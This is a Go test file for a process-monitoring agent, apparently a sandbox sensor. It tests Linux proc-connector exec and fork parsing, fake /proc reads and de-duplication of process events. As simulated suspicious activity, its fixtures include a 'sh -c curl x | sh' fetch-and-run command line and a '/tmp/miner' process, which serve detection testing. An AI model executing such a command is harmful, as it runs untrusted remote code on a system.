package agent

import (
	"context"
	"encoding/binary"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"testing"
	"time"
)

// cnProcMsg builds one netlink message as the kernel sends it (cn_proc.h).
func cnProcMsg(idx, what, pid, tgid uint32) []byte {
	le := binary.LittleEndian
	b := make([]byte, nlmsgHdrLen+cnMsgLen+procEventHdrLen+8+2) // nlmsg_len not a multiple of 4: exercises NLMSG_ALIGN
	le.PutUint32(b[0:], uint32(len(b)))
	m := b[nlmsgHdrLen:]
	le.PutUint32(m[0:], idx)
	le.PutUint32(m[4:], cnValProc)
	ev := m[cnMsgLen:]
	le.PutUint32(ev[0:], what)
	le.PutUint32(ev[16:], pid)
	le.PutUint32(ev[20:], tgid)
	return append(b, 0, 0) // pad to 4
}

// Only execs of thread-group leaders from the proc connector count; forks,
// a thread's exec record, other connectors and a truncated tail do not.
func TestParseExecsKeepsOnlyProcessExecs(t *testing.T) {
	var d []byte
	d = append(d, cnProcMsg(cnIdxProc, procEventExec, 4242, 4242)...)
	d = append(d, cnProcMsg(cnIdxProc, 0x1 /* FORK */, 5000, 5000)...)
	d = append(d, cnProcMsg(cnIdxProc, procEventExec, 4300, 4299)...) // a thread
	d = append(d, cnProcMsg(7, procEventExec, 6000, 6000)...)         // another connector
	d = append(d, cnProcMsg(cnIdxProc, procEventExec, 4343, 4343)...)
	d = append(d, 0xff, 0x00, 0x00) // truncated garbage
	if got := parseExecs(d); !slices.Equal(got, []uint32{4242, 4343}) {
		t.Fatalf("pids = %v", got)
	}
}

// The subscription is what the kernel's cn_proc expects: NLMSG_DONE, the
// proc connector's id, a 4-byte PROC_CN_MCAST_LISTEN.
func TestListenMessageSubscribesToProcEvents(t *testing.T) {
	b, le := listenMsg(0), binary.LittleEndian
	if len(b) != 40 || le.Uint32(b[0:]) != 40 || le.Uint16(b[4:]) != 3 ||
		le.Uint32(b[16:]) != cnIdxProc || le.Uint32(b[20:]) != cnValProc || le.Uint16(b[32:]) != 4 || le.Uint32(b[36:]) != procCnMcastListen {
		t.Fatalf("% x", b)
	}
}

// fakeExecs fires processes on demand, as the kernel would on exec.
type fakeExecs struct{ fire chan [2]Proc }

func (f fakeExecs) Watch(ctx context.Context, fn func(p, parent Proc)) error {
	for {
		select {
		case <-ctx.Done():
			return nil
		case e := <-f.fire:
			fn(e[0], e[1])
		}
	}
}

// #36: a process that lives between two polls is reported once, with its
// parent, through the exec watcher; one that is still alive at the next
// poll is not reported a second time by the poller; nothing before the
// baseline is reported.
func TestShortLivedProcessIsReportedOnceThroughExecEvents(t *testing.T) {
	h := newHost(t, makeZip(t, map[string]string{"a": "b"}))
	src := &fakeSrc{procs: []Proc{{PID: 10, PPID: 1, Name: "bash", Cmdline: "bash"}}}
	ex := fakeExecs{fire: make(chan [2]Proc)}
	a, err := New(Config{
		BaseURL: h.srv.URL, Dest: filepath.Join(t.TempDir(), "temp"), Sources: Sources{Procs: src, Net: src, Reg: src, Execs: ex, TreeRoot: func(p Proc) bool { return p.PID == 10 }},
		PollIdle: 5 * time.Millisecond, PollActive: 5 * time.Millisecond,
		TreeEvery: 5 * time.Millisecond, SniffEvery: 50 * time.Millisecond, Logf: t.Logf,
	})
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() { a.Run(ctx); close(done) }()
	defer func() { cancel(); <-done }()
	h.session.Store("id1")
	bash := Proc{PID: 10, PPID: 1, Name: "bash"}
	waitFor(t, "baseline", func() bool { return h.count("proctree") >= 2 })
	time.Sleep(120 * time.Millisecond) // the proc baseline is primed
	flash := Proc{PID: 20, PPID: 10, Name: "sh", Path: "/usr/bin/sh", Cmdline: "sh -c curl x | sh"}
	ex.fire <- [2]Proc{flash, bash} // never in any poll: exits before the next one
	stay := Proc{PID: 21, PPID: 10, Name: "miner", Path: "/tmp/miner", Cmdline: "/tmp/miner"}
	ex.fire <- [2]Proc{stay, bash}
	src.set(func(f *fakeSrc) { f.procs = append(f.procs, stay) }) // still running at the next polls
	time.Sleep(300 * time.Millisecond)                            // several polls and flushes
	var all []ProcEvent
	h.mu.Lock()
	for _, b := range h.posts["proc"] {
		var evs []ProcEvent
		json.Unmarshal(b, &evs)
		all = append(all, evs...)
	}
	h.mu.Unlock()
	if len(all) != 2 || all[0].Id != 20 || all[0].CommandLine != "sh -c curl x | sh" || all[0].ParentProcessName != "bash" ||
		all[0].ParentProcessId != 10 || all[1].Id != 21 {
		t.Fatalf("proc events: %+v", all)
	}
}

// Before the first poll there is no baseline: an exec then (the analyst's
// own session starting up) is not the sample's, so it is not reported.
func TestExecBeforeTheBaselineIsNotReported(t *testing.T) {
	var d procDiff
	p := Proc{PID: 5, Name: "sh"}
	if d.Saw(p) {
		t.Fatal("reported before the baseline")
	}
	d.New(nil)
	if !d.Saw(p) || d.Saw(p) {
		t.Fatal("after the baseline: new once, then known")
	}
}

// Seen on Windows Server 2025 (#37): exec events arrive after the poll
// that caught the same process, so they must match it by PID and image,
// whatever path each side could read.
func TestExecEventMatchesThePollByPIDAndImage(t *testing.T) {
	var d procDiff
	d.New(nil)
	cmd := Proc{PID: 7, Name: "cmd.exe", Path: `C:\Windows\System32\cmd.exe`, Cmdline: "cmd /c x"}
	d.New([]Proc{cmd})
	if d.Saw(Proc{PID: 7, Name: "cmd.exe", Cmdline: "cmd /c x"}) { // exited by now: no path
		t.Fatal("reported twice: once by the poll, once by the late exec event")
	}
	d.New(nil) // it exited; the event is a poll late
	if d.Saw(Proc{PID: 7, Name: "cmd.exe", Cmdline: "cmd /c x"}) {
		t.Fatal("reported twice after one more poll")
	}
	// A poll that caught a process exiting read no command line: the exec
	// event, which has it, still goes out.
	d.New([]Proc{{PID: 8, Name: "cmd.exe"}})
	if !d.Saw(Proc{PID: 8, Name: "cmd.exe", Cmdline: "cmd /c cherry-flash-1"}) {
		t.Fatal("exec event dropped because an incomplete poll entry matched")
	}
	// The kernel's image name is cut to 14 characters.
	d.New([]Proc{{PID: 9, Name: "averylongname-installer.exe", Path: `C:\x`, Cmdline: "i"}})
	if d.Saw(Proc{PID: 9, Name: "averylongname-", Cmdline: "i"}) {
		t.Fatal("truncated kernel image name not matched")
	}
	if !d.Saw(Proc{PID: 9, Name: "other.exe", Cmdline: "o"}) {
		t.Fatal("a reused PID with another image is a new process")
	}
}

// cnForkMsg builds one PROC_EVENT_FORK message (cn_proc.h fork_proc_event).
func cnForkMsg(ppid, ptgid, cpid, ctgid uint32) []byte {
	le := binary.LittleEndian
	b := make([]byte, nlmsgHdrLen+cnMsgLen+procEventHdrLen+16)
	le.PutUint32(b[0:], uint32(len(b)))
	m := b[nlmsgHdrLen:]
	le.PutUint32(m[0:], cnIdxProc)
	le.PutUint32(m[4:], cnValProc)
	ev := m[cnMsgLen:]
	le.PutUint32(ev[0:], procEventFork)
	for i, v := range []uint32{ppid, ptgid, cpid, ctgid} {
		le.PutUint32(ev[procEventHdrLen+4*i:], v)
	}
	return b
}

// The exec event has no parent, so a child gone from /proc needs the fork
// record's: new processes keep their parent's tgid (even when a thread of
// it forked); new threads are not processes.
func TestParseProcEventsKeepsForksOfProcessesWithTheParentProcess(t *testing.T) {
	var d []byte
	d = append(d, cnForkMsg(101, 100, 200, 200)...) // thread 101 of process 100 forks
	d = append(d, cnForkMsg(100, 100, 102, 100)...) // a new thread of 100
	d = append(d, cnProcMsg(cnIdxProc, procEventExec, 200, 200)...)
	want := []cnEvent{{pid: 200, parent: 100}, {exec: true, pid: 200}}
	if got := parseProcEvents(d); !slices.Equal(got, want) {
		t.Fatalf("events = %+v", got)
	}
}

// A fork loop must not grow the table without bound: the oldest entries go.
func TestForkTableStaysBoundedUnderAForkLoop(t *testing.T) {
	var f forkTable
	for i := range uint32(forkTableMax + 10) {
		f.put(1000+i, 1)
	}
	if len(f.parent) != forkTableMax {
		t.Fatalf("table holds %d", len(f.parent))
	}
	if _, ok := f.get(1000); ok {
		t.Fatal("oldest entry not evicted")
	}
	if p, ok := f.get(1000 + forkTableMax + 9); !ok || p != 1 {
		t.Fatal("newest entry lost")
	}
}

// procTree writes a fake /proc: per PID, the files given (exe is a symlink).
func procTree(t *testing.T, procs map[string]map[string]string) string {
	t.Helper()
	root := t.TempDir()
	for pid, files := range procs {
		dir := filepath.Join(root, pid)
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
		for name, body := range files {
			var err error
			if name == "exe" {
				err = os.Symlink(body, filepath.Join(dir, name))
			} else {
				err = os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644)
			}
			if err != nil {
				t.Fatal(err)
			}
		}
	}
	return root
}

// The kernel e2e lost 1-5 of 20 `sh -c :` children: gone from /proc before
// the watcher read them, they were dropped. They must still be reported,
// with the fork event's parent, the parent's name and a Note.
func TestExecGoneFromProcIsReportedWithItsForkParentNotDropped(t *testing.T) {
	root := procTree(t, map[string]map[string]string{
		"100": {"exe": "/usr/bin/bash", "stat": "100 (bash) S 1 0", "comm": "bash\n"},
	})
	var f forkTable
	f.put(200, 100)
	p, ok := readExec(root, 200, &f, make([]byte, maxCmdline))
	if !ok || p.PID != 200 || p.PPID != 100 || p.Name != "bash" || p.Note != noteGone {
		t.Fatalf("readExec = %+v, %v", p, ok)
	}
	ev := procEventOf(p, Proc{PID: 100, Name: readName(root, 100)})
	if ev.Note == "" || ev.ParentProcessId != 100 || ev.ParentProcessName != "bash" {
		t.Fatalf("event = %+v", ev)
	}
	// No fork record either (evicted, or forked before the watch): still reported.
	if p, ok := readExec(root, 300, &f, nil); !ok || p.PID != 300 || p.Note != noteGone {
		t.Fatalf("readExec without fork record = %+v, %v", p, ok)
	}
	// A kernel thread's child (kthreadd's fork) is still left out.
	f.put(400, kthreadd)
	if _, ok := readExec(root, 400, &f, nil); ok {
		t.Fatal("kernel thread reported")
	}
}

// An exited but unreaped child keeps only stat: reported with comm and
// ppid from it, and a Note saying why there is no command line.
func TestExecReadAfterExitKeepsStatCommAndSaysWhy(t *testing.T) {
	root := procTree(t, map[string]map[string]string{
		"300": {"stat": "300 (cherry flash) Z 100 0", "cmdline": ""},
		"301": {"stat": "301 (sh) S 100 0", "exe": "/usr/bin/dash", "cmdline": "sh\x00-c\x00:\x00cherry-flash-1\x00"},
	})
	p, ok := readExec(root, 300, nil, make([]byte, maxCmdline))
	if !ok || p.Name != "cherry flash" || p.PPID != 100 || p.Cmdline != "" || p.Note != noteNoCmdline {
		t.Fatalf("readExec = %+v, %v", p, ok)
	}
	// Alive: complete, no Note.
	if p, _ := readExec(root, 301, nil, make([]byte, maxCmdline)); p.Name != "dash" || p.Cmdline != "sh -c : cherry-flash-1" || p.Note != "" {
		t.Fatalf("readExec = %+v", p)
	}
}

// Partial records against the poller and each other: a gone record's name
// is its parent's, so it is matched by PID + parent, not image; a record
// without a command line adds nothing to one the poll already had.
func TestPartialExecRecordsAreReportedOnceAgainstPollAndEachOther(t *testing.T) {
	var d procDiff
	d.New(nil)
	if !d.Saw(Proc{PID: 7, PPID: 1, Name: "systemd", Note: noteGone}) {
		t.Fatal("gone record dropped")
	}
	// systemd-executor's second exec of the same gone PID: same parent.
	if d.Saw(Proc{PID: 7, PPID: 1, Name: "systemd", Note: noteGone}) {
		t.Fatal("second exec of a gone PID reported twice")
	}
	// The same PID under another parent is another process (reuse).
	if !d.Saw(Proc{PID: 7, PPID: 50, Name: "bash", Note: noteGone}) {
		t.Fatal("reused PID under another parent dropped")
	}
	// The poll caught a process alive (full exe name); the watcher, late,
	// read only the zombie's comm, cut to 15 bytes by the kernel.
	d.New([]Proc{{PID: 8, PPID: 1, Name: "averylongbinaryname", Path: "/tmp/averylongbinaryname", Cmdline: "x"}})
	if d.Saw(Proc{PID: 8, PPID: 1, Name: "averylongbinary", Note: noteNoCmdline}) {
		t.Fatal("zombie read reported again after the poll")
	}
	// The poll caught it exiting (no command line), the watcher too.
	d.New([]Proc{{PID: 9, PPID: 1, Name: "sh"}})
	if d.Saw(Proc{PID: 9, PPID: 1, Name: "sh", Note: noteNoCmdline}) {
		t.Fatal("two incomplete records of one process both reported")
	}
	// The poll caught it alive; the watcher found it gone.
	d.New([]Proc{{PID: 10, PPID: 3, Name: "curl", Cmdline: "curl x"}})
	if d.Saw(Proc{PID: 10, PPID: 3, Name: "sh", Note: noteGone}) {
		t.Fatal("gone record reported after the poll had the process")
	}
}
